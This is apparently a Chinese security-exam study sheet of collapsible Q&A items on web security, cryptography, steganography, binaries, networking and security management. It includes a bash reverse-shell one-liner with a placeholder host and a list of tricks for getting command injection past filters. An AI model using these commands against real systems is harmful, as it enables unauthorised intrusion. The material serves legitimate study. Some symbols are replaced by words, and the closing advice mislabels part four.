以下是整理后的 Markdown 结构文档，按原内容分类并**折叠答案**（使用 `<details>` 标签），同时**补充了新知识点**（标注为 🆕）。可直接用于背诵或笔记。

---

# Web 安全 知识清单（折叠答案版）

> 说明：点击每条题目下方的“展开答案”查看内容。带 🆕 的为新增知识点。

---

## 一、Web 安全基础

<details>
<summary>命令执行函数有哪些？</summary>

`system()`、`passthru()`、`shell_exec()`、`exec()`、反引号 `` ` ``

</details>

<details>
<summary>SQL 注入的有效防御方式？</summary>

参数化查询（PreparedStatement）、ORM 框架、数据库权限最小化。关键字过滤不可靠；输出 HTML 实体编码是 XSS 防御，不是 SQL 注入防御。

</details>

<details>
<summary>XSS 分为哪几类？</summary>

- 存储型（存入数据库）
- 反射型（诱导点击恶意 URL）
- DOM 型（纯客户端，不与服务器交互）

</details>

<details>
<summary>XSS 的有效防御方式？</summary>

HTML 转义多种特殊字符、CSP（内容安全策略）、HttpOnly Cookie。仅转义 "双箭头" 不够。

</details>

<details>
<summary>文件上传的有效防御方式？</summary>

扩展名白名单、存储在 Web 根目录外、重命名文件、第三方扫描。仅验证 Content-Type 不可靠（可篡改）。

</details>

<details>
<summary>PHP 中绝对等于的运算符？</summary>

`===`

</details>

<details>
<summary>读取外部 XML 时应如何防护？</summary>

关闭 DTD 解析（防 XXE）。

</details>

<details>
<summary>前端如何避免注入？</summary>

避免 `eval()`，改用 `JSON.parse()`。

</details>

<details>
<summary>🆕 CSRF 与 XSS 的区别？</summary>

CSRF（跨站请求伪造）利用用户已登录的会话发起非预期请求，不依赖窃取 Cookie；防御用 CSRF Token、SameSite Cookie、校验 Referer。XSS 是注入恶意脚本，防御用转义、CSP、HttpOnly。

</details>

<details>
<summary>🆕 SSRF 是什么？常见防御？</summary>

服务端请求伪造：攻击者让服务器访问内网/本地资源。防御：限制协议与目标地址白名单、禁用危险协议（file、gopher、dict）、校验内网 IP、限制重定向。

</details>

<details>
<summary>🆕 常见命令执行绕过思路？</summary>

空格绕过（`$IFS`、`${IFS}`、`左箭头`、`%09`）、关键字拼接（`a=b;c=a$b`）、编码绕过（base64）、通配符（`/bin/c?t`）、无回显时用 DNSlog/延时外带。

</details>

<details>
<summary>🆕 SQL 注入常见类型？</summary>

联合查询、报错注入、布尔盲注、时间盲注、堆叠注入、二次注入、宽字节注入。防御核心仍是参数化查询。

</details>

<details>
<summary>🆕 文件包含漏洞（LFI/RFI）防御？</summary>

白名单限制可包含文件、禁止远程包含（`allow_url_include=Off`）、过滤 `../` 与协议伪封装、限制包含目录。

</details>

<details>
<summary>🆕 反序列化漏洞是什么？</summary>

应用将不可信数据反序列化为对象，触发魔术方法（如 PHP `__destruct`、`__wakeup`）执行危险操作。防御：不反序列化不可信数据、签名校验、使用安全序列化格式（JSON）。

</details>

---

## 二、密码学

<details>
<summary>对称加密算法有哪些？</summary>

AES、DES、3DES

</details>

<details>
<summary>非对称加密算法有哪些？</summary>

RSA、ECC

</details>

<details>
<summary>非对称加密的适用场景？</summary>

SSL/TLS 证书验证、数字签名、密钥交换、比特币签名。不适合大型文件加密（速度慢）。

</details>

<details>
<summary>MD5 的特点？</summary>

输出 128 位，存在碰撞攻击，不适合安全场景。

</details>

<details>
<summary>SHA-256 的特点？</summary>

输出 256 位，可用于完整性校验。

</details>

<details>
<summary>哈希函数的特性？</summary>

单向不可逆、加盐防御彩虹表、HMAC 需密钥。

</details>

<details>
<summary>Base64 的编码特征？</summary>

大小写字母 + 数字 + `+` `/`，尾部可能有 `=` 或 `==`。

</details>

<details>
<summary>URL 编码的特征？</summary>

含 `%`

</details>

<details>
<summary>摩斯密码的特征？</summary>

点划（`.` `-`）

</details>

<details>
<summary>云影密码的特征？</summary>

密文由 `01248` 数字构成。

</details>

<details>
<summary>JSFuck 的特征？</summary>

由 `[]()!+` 构成。

</details>

<details>
<summary>aaencode 的特征？</summary>

含颜文字表情符号。

</details>

<details>
<summary>RSA 常见攻击方式？</summary>

模数分解（p、q 不当）、低加密指数攻击（e 很小）、共模攻击（同一明文不同公钥）、费马分解（p、q 相近）。

</details>

<details>
<summary>🆕 AES 的分组长度与密钥长度？</summary>

分组长度固定 128 位；密钥长度可为 128/192/256 位（AES-128/192/256）。工作模式常见 ECB（不安全）、CBC、CTR、GCM。

</details>

<details>
<summary>🆕 ECB 模式为什么危险？</summary>

相同明文块产生相同密文块，可泄露数据模式（如 ECB 企鹅图）。应使用 CBC/GCM 等模式并加随机 IV。

</details>

<details>
<summary>🆕 哈希长度扩展攻击是什么？</summary>

对 `H(secret || message)` 类构造，攻击者无需知道 secret 即可在已知哈希后追加数据。防御：用 HMAC 而非简单拼接。

</details>

<details>
<summary>🆕 数字签名与加密的区别？</summary>

加密用接收方公钥（保密）；签名用发送方私钥（认证与完整性）。签名后可用发送方公钥验证。

</details>

---

## 三、杂项与隐写

<details>
<summary>PNG 文件头与文件尾？</summary>

文件头：`89504E47`；文件尾：`AE426082`

</details>

<details>
<summary>JPG 文件头与文件尾？</summary>

文件头：`FFD8FF`；文件尾：`FFD9`

</details>

<details>
<summary>exiftool 的用途？</summary>

查看/提取文件元数据。

</details>

<details>
<summary>stegsolve 的用途？</summary>

LSB 隐写分析、通道查看。

</details>

<details>
<summary>binwalk 的用途？</summary>

分离隐藏文件、固件分析。

</details>

<details>
<summary>strings 的用途？</summary>

搜索可打印字符串。

</details>

<details>
<summary>Wireshark 的用途？</summary>

流量包分析。

</details>

<details>
<summary>foremost 的用途？</summary>

文件分离/提取。

</details>

<details>
<summary>零宽字节隐写常用字符？</summary>

`U+200B`、`U+200C` 可隐藏信息。

</details>

<details>
<summary>🆕 GIF 文件头？</summary>

`47494638`（GIF8）

</details>

<details>
<summary>🆕 ZIP 文件头？</summary>

`504B0304`

</details>

<details>
<summary>🆕 图片隐写常见方向？</summary>

LSB 低位隐写、文件尾追加数据、EXIF 注释、多图拼接（binwalk/foremost 分离）、盲水印、JPG 冗余字段。

</details>

---

## 四、二进制与逆向

<details>
<summary>PE 文件结构包含哪些？</summary>

DOS 头、节表、导入表、导出表。ELF 头不属于 PE。

</details>

<details>
<summary>栈溢出的核心原理？</summary>

覆盖返回地址控制执行流。

</details>

<details>
<summary>格式化字符串写值用哪个格式符？</summary>

`%n`

</details>

<details>
<summary>UPX 是什么？</summary>

常见壳，需脱壳后分析。

</details>

<details>
<summary>IDA Pro 的用途？</summary>

静态反汇编。

</details>

<details>
<summary>OllyDbg / x64dbg 的用途？</summary>

动态调试。

</details>

<details>
<summary>🆕 ELF 文件头魔数？</summary>

`7F 45 4C 46`（`\x7fELF`）

</details>

<details>
<summary>🆕 常见保护机制缩写？</summary>

Canary（栈保护）、NX/DEP（不可执行）、PIE/ASLR（地址随机化）、RELRO（GOT 保护）。

</details>

---

## 五、网络与系统

<details>
<summary>只允许 192.168.1.80/32 访问，可用哪些手段？</summary>

本机防火墙、网络防火墙、`hosts.allow` / `hosts.deny`

</details>

<details>
<summary>DDOS 反射攻击中反射倍数最大的是？</summary>

MEMCACHE

</details>

<details>
<summary>Python 启动 HTTP 服务的命令？</summary>

`python3 -m http.server 9000`

</details>

<details>
<summary>反弹 shell 的典型命令？</summary>

`/bin/bash -i >& /dev/tcp/IP/PORT 0>&1`

</details>

<details>
<summary>查找 SUID 文件的命令？</summary>

`find / -perm -4000`

</details>

<details>
<summary>🆕 Linux 查看开放端口的命令？</summary>

`ss -tulnp` 或 `netstat -tulnp`

</details>

<details>
<summary>🆕 常见 Web 端口？</summary>

HTTP 80、HTTPS 443、Tomcat 8080、MySQL 3306、Redis 6379、SSH 22、RDP 3389。

</details>

---

## 六、应急响应与安全评估

<details>
<summary>应急响应的目标？</summary>

最小化事件的影响。

</details>

<details>
<summary>哪些属于静态数据提取类型？</summary>

系统日志、系统进程、文件元数据属于静态数据；网络数据包不属于（属于动态数据）。

</details>

<details>
<summary>安全评估的方法包括哪些？</summary>

风险评估、威胁建模、渗透测试；“减少扫描”不属于安全评估方法。

</details>

<details>
<summary>不属于入侵检测系统的是？</summary>

IETF（互联网工程任务组，是标准组织）。

</details>

<details>
<summary>TCP 序号猜测可实施什么攻击？</summary>

TCP 会话劫持攻击。

</details>

<details>
<summary>不属于数据库基本安全机制的是？</summary>

电磁屏蔽（属于物理层面防护）。

</details>

<details>
<summary>基于特征的 IDS 做出反应需要什么？</summary>

特征库。

</details>

<details>
<summary>不属于入侵检测收集的信息是？</summary>

目录和文件的内容（通常收集日志、非期望行为、物理入侵信息）。

</details>

<details>
<summary>安全评估的目的？</summary>

漏洞分析。

</details>

<details>
<summary>🆕 应急响应标准流程（PDCERF）？</summary>

准备（Preparation）→ 检测（Detection）→ 抑制（Containment）→ 根除（Eradication）→ 恢复（Recovery）→ 总结/事后分析（Follow-up）。

</details>

<details>
<summary>🆕 常见日志位置（Linux）？</summary>

`/var/log/secure`（认证）、`/var/log/messages`（系统）、`/var/log/auth.log`（Debian 系认证）、Web 访问日志如 `/var/log/nginx/access.log`。

</details>

---

## 七、网络协议与设备

<details>
<summary>POP3 端口？</summary>

TCP 110

</details>

<details>
<summary>目标计算机与网关通信失败且导致重定向的攻击？</summary>

ARP 欺骗。

</details>

<details>
<summary>“UDP 提供可靠传输”这个描述正确吗？</summary>

错误，UDP 不可靠。

</details>

<details>
<summary>ASPX 网站的配置文件？</summary>

`web.config`

</details>

<details>
<summary>防止 MAC 地址泛洪攻击的方法？</summary>

端口安全（Port Security）。

</details>

<details>
<summary>🆕 常见协议默认端口？</summary>

FTP 21、SSH 22、Telnet 23、SMTP 25、DNS 53、HTTP 80、POP3 110、IMAP 143、HTTPS 443、MySQL 3306、RDP 3389。

</details>

---

## 八、编程与密码学基础

<details>
<summary>Python 实例调用方法的语法？</summary>

`f.add_food()`

</details>

<details>
<summary>Python 私有方法的命名？</summary>

`__add_one`（双下划线开头）。

</details>

<details>
<summary>MD5 主循环轮数？</summary>

4 轮

</details>

<details>
<summary>🆕 Python 中 `==` 与 `is` 的区别？</summary>

`==` 比较值相等；`is` 比较对象身份（内存地址）。小整数/字符串驻留可能导致 `is` 偶然为真，不应依赖。

</details>

---

## 九、信息安全管理体系（ISO/IEC 27001）

<details>
<summary>CIA 三要素？</summary>

保密性、完整性、可用性。

</details>

<details>
<summary>ISO/IEC 27001 的性质？</summary>

信息安全管理体系要求标准，可用于第三方认证。

</details>

<details>
<summary>风险值由什么决定？</summary>

不仅由资产重要程度决定（还涉及威胁、脆弱性）。

</details>

<details>
<summary>等级保护 2.0 第三级测评周期？</summary>

每年至少一次（“每两年”为错误）。

</details>

<details>
<summary>残余风险的定义？</summary>

采取安全措施后剩余的风险，而非完全消除。

</details>

<details>
<summary>BIA（业务影响分析）的作用？</summary>

业务连续性管理的基础，用于识别业务关键程度及最大可接受中断时间。

</details>

<details>
<summary>ISO/IEC 27005 是什么？</summary>

信息安全风险评估的具体指南。

</details>

---

## 十、风险处理与安全原则

<details>
<summary>风险处理策略有哪些？</summary>

风险规避、风险转移、风险减轻、风险接受。“风险放大”不属于标准策略。

</details>

<details>
<summary>渗透测试的前提？</summary>

必须获得目标系统的明确授权。

</details>

<details>
<summary>SQL 注入的有效防御？</summary>

参数化查询、输入验证。仅靠关键字过滤不够。

</details>

<details>
<summary>🆕 最小权限原则的含义？</summary>

主体只授予完成其任务所必需的最小权限，降低误用与攻击面。

</details>

<details>
<summary>🆕 纵深防御（Defense in Depth）的含义？</summary>

部署多层互补的安全控制，单层失效时仍有其他层防护。

</details>

---

## 十一、高频混淆点速记

<details>
<summary>MD5 输出长度？</summary>

128 位（不是 256）。

</details>

<details>
<summary>AES 属于哪类加密？</summary>

对称加密。

</details>

<details>
<summary>RSA/ECC 属于哪类加密？</summary>

非对称加密。

</details>

<details>
<summary>SHA-256 属于什么算法？</summary>

哈希算法（不是加密算法）。

</details>

<details>
<summary>数据库审计形式中不属于 Oracle 提供的是？</summary>

备份审计。

</details>

<details>
<summary>应急响应流程的最后阶段？</summary>

事后分析。

</details>

<details>
<summary>PKI 服务器身份认证证书是？</summary>

服务器证书。

</details>

<details>
<summary>🆕 HTTPS 默认端口与所用协议？</summary>

443，基于 TLS（前身 SSL）。

</details>

<details>
<summary>🆕 对称与非对称加密的组合使用（混合加密）？</summary>

用非对称加密交换/加密对称密钥，再用对称加密（如 AES）加密大量数据，兼顾安全与效率（TLS 即如此）。

</details>

---

> **背诵建议**：优先掌握第一、二、四部分（Web 安全基础、密码学、应急响应与安全评估），这些在近年赛项理论题中出现频率最高。🆕 标记项为补充扩展，可按需记忆。